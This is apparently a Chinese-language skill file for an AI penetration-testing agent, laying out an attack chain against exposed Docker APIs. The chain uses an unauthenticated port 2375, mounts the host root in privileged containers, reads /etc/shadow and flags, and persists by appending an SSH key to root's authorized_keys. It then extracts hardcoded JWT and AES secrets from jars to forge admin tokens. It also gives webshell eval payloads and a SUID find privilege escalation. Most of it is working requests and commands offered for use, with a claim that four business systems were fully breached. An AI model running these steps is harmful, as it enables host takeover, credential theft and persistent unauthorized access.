---
name: docker-escape-jar-secrets
description: "目标开放 Docker 2375 未授权时用:创建特权容器挂载宿主机根目录逃逸 → 从 jar/源码提密钥 → API 认证绕过,含 SUID 与 webshell 提权要点。"
---

# SKILL: Docker 逃逸 → 源码密钥提取 → API 认证绕过

> 2026-08-04 RavenII 实战验证: 一条链拿到宿主机 root + 4 个业务系统全部打穿。
> 核心思想: **静态提取漏掉的密钥, 直接从宿主机/容器源码里读** —— 这是 API 发现
> 的 P5 路径: 逃逸后读 app.jar → javap 反编译 → 硬编码 JWT/AES 密钥 → 伪造令牌。

## 触发条件

- 端口扫描发现 2375/2376 (Docker API) 开放
- 拿到宿主机/容器文件系统访问权限后需要业务系统凭据
- Java 业务系统 (Spring Boot jar) 需要提取硬编码密钥

## 1. Docker API 未授权检测与逃逸

```http
# 检测 (fscan 会扫到 2375)
GET  http://TARGET:2375/version                    # 200 = 未授权
GET  http://TARGET:2375/containers/json?all=1      # 容器清单 (看服务→端口映射, 反推业务系统)
GET  http://TARGET:2375/images/json                # 镜像清单

# 逃逸: 创建特权容器挂载宿主机根目录
POST http://TARGET:2375/containers/create?name=pwn
{ "Image": "nginx:alpine",
  "Cmd": ["/bin/sh", "-c", "sleep 600"],
  "HostConfig": { "Binds": ["/:/mnt:rw"], "Privileged": true } }

POST http://TARGET:2375/containers/{id}/start

# 执行命令 (读宿主机文件)
POST http://TARGET:2375/containers/{id}/exec
{ "AttachStdout": true, "AttachStderr": true, "Cmd": ["ls", "/mnt/root"] }
POST http://TARGET:2375/exec/{exec_id}/start  {"Detach": false}
```

**⚠️ 更快: 单次容器直接 Cmd 读文件, 免 exec 链 (2026-08-12 <IP> 实测首选)**:
exec 端点要 create+start+exec+exec/start 四步, 且 busybox/alpine 里 exec 交互常出幺蛾子;
单次容器把命令写进 Cmd, start 后直接从 logs 读回输出, 一次搞定:
```http
POST http://TARGET:2375/containers/create
{ "Image": "nginx:alpine",
  "Cmd": ["/bin/sh","-c","cat /host/root/flag4.txt; grep '^root:' /host/etc/shadow; ls -la /host/root/"],
  "HostConfig": { "Binds": ["/:/host"], "NetworkMode": "none" } }   # NetworkMode:none 避免容器名冲突/网络噪音
POST http://TARGET:2375/containers/{id}/start
GET  http://TARGET:2375/containers/{id}/logs?stdout=1&stderr=1      # 输出即命令结果
DELETE http://TARGET:2375/containers/{id}?force=1                   # 用完即删 (实测残留 restarting 容器会刷屏)
```
- logs 响应带 Docker 流前缀 `\x01\x00\x00\x00\x00\x00\x00` — Python 里 `replace("\x01\x00\x00\x00\x00\x00\x00","")` 再读
- 大量文件用 `for f in ...; do echo "--- $f ---"; cat $f; done` 一次容器批量拉, 别开多个容器

**逃逸后 root 持久化: 写 SSH 公钥免密登录 (实测 uid=0)**:
```sh
# 生成 ed25519 密钥对 → 追加公钥到宿主机 authorized_keys
echo "<ssh-ed25519 公钥>" >> /host/root/.ssh/authorized_keys
# 之后 ssh -i pwn_key root@TARGET → uid=0(root) 完全控制 (比每次开容器读文件高效得多)
# 顺带读: /host/root/.bash_history /root/.mysql_history (历史命令=密码线索)
#         /host/root/conf/*.conf (nps/npc 隧道配置 vkey) /root/manage.sh /root/start_vnc.sh
```

**逃逸后业务侧速取 (docker 全家桶)**:
- 读容器环境变量拿数据库密码: `docker inspect <容器> --format '{{range .Config.Env}}{{println .}}{{end}}'`
  → MYSQL_ROOT_PASSWORD 直接明文暴露 (mysql-target 容器实测 = root)
- 容器内配置/反编译: `docker exec <容器> cat /tmp/cls/BOOT-INF/classes/application.properties`
  → `docker exec <容器> javap -c -p /tmp/cls/BOOT-INF/classes/com/.../controller/*.class` grep ldc 提硬编码凭据
- MySQL 容器 root/root 外部 3307 被拒 (Access denied for 'root'@'<IP>') 时:
  `docker exec mysql-target mysql -uroot -proot -e "show databases"` 容器内直连可用
1. `/mnt/root/*.txt` `*.jar` `manage.sh` — root 目录 = 应用部署包/脚本/flag
2. `/mnt/var/www/` — Apache 站点源码 (web 服务代码全在这里)
3. `/mnt/var/lib/mysql/` — MySQL 数据文件 (ibdata1 可 strings 搜 flag)
4. `/mnt/etc/shadow` — 用户哈希 (配合 SUID find / 爆破)
5. `/mnt/data/*.db` — SQLite 业务库 (api_tokens 表 = 内部服务 token!)
6. `/mnt/home/*/` — 用户目录 (flag 常在此)

**坑**: 容器内直接执行宿主机二进制 (如 /mnt/usr/bin/python2.7) 会因 glibc 不匹配失败;
nginx:alpine 容器只做文件读写, 需要执行时从 web 侧 webshell 跑宿主机原生工具。

## 2. jar 反编译提取硬编码密钥 (打 Java 业务系统的金矿)

宿主机 `/root/<app>-platform/` 下有 app.jar。反编译流程:

```sh
# openjdk:8-jdk 容器挂载 /, 提取 class 后 javap
unzip -o -q /mnt/root/<app>/app.jar 'BOOT-INF/classes/com/target/*' -d /tmp/x
javap -c -p /tmp/x/.../controller/*Controller.class   # 看路由 + 逻辑
javap -v -p /tmp/x/.../util/JwtUtil.class              # 常量池 String = 密钥!

# 快速 grep 密钥 (不用完整反编译)
strings /mnt/root/<app>/app.jar | grep -iE 'secret|jwt|token|key' | head
```

**实战提取的密钥形态**:
- JWT secret: `ConstantValue: String shield-hardcoded-secret-key-2024` (JwtUtil.class)
- AES key: `ldc #5 // String shield-hardcoded-secret-key-2024` (SHA-256→AES/ECB/PKCS5)
- 静态密码: LoginController 里 `ldc #17 // String 123456` (任意 8 位工号 + 123456)
- **token 直接等于密钥**: 鉴权代码是 `Bearer <token>`.equals("star-hardcoded-secret-key-2024")
  明文比较而非签名校验 → token 就是密钥本身!

**利用**:
- JWT 伪造: HS256(secret) 签 payload {"sub":"admin","role":"SUPER_ADMIN","iat","exp"}
- 未授权接口: Bearer 直接带密钥 (明文比较型)
- AES 解密密码: `hashlib.sha256(secret).digest()` 作 key, ECB 解密 base64

## 3. 靶场自带 webshell 发现 (web 源码目录必查)

```sh
ls /var/www/html/ | grep -iE 'shell|php$'    # shell.php / xiao.php / 2.php 常见
# xiao.php: <?php eval($_REQUEST[1]);?>  → ?1=system('id')
# shell.php: eval($_POST['pass'])
# 2.php: 冰蝎/蚁剑加密马 (AES key e45e329feb5d925b)
```

## 4. SUID 提权 (www-data → root 读文件)

```sh
find / -perm -4000 -type f 2>/dev/null | grep -v docker
# /usr/bin/find 有 SUID → find /etc/shadow -exec cat {} \;
# 不需要交互 shell, 一行命令读任意 root 文件
```

## 5. 图片内嵌 flag 的识别 (OCR + 列投影)

flag 可能是 WordPress 附件图片 (wp_posts 里 post_type='attachment')。识别:
1. `python chrome-hack/scripts/captcha_ocr.py flag.png` — 多候选投票
2. PIL 放大 3-4 倍 + 灰度 + 列投影切字符, 逐字符 LR 签名比对候选, 消除 o/0、l/1 歧义
3. 32 位 hex hash 校验: `re.fullmatch(r'[0-9a-f]{32}', inner)` 必须全 hex

## 关联

- `chrome-hack` skill: 浏览器侧 API 发现 (本 skill 是其源码侧补充)
- `pentest-discipline`: 流程纪律 (异步轮询/产出索引)
- 详细案例: 见 `references/ravenii-case.md`
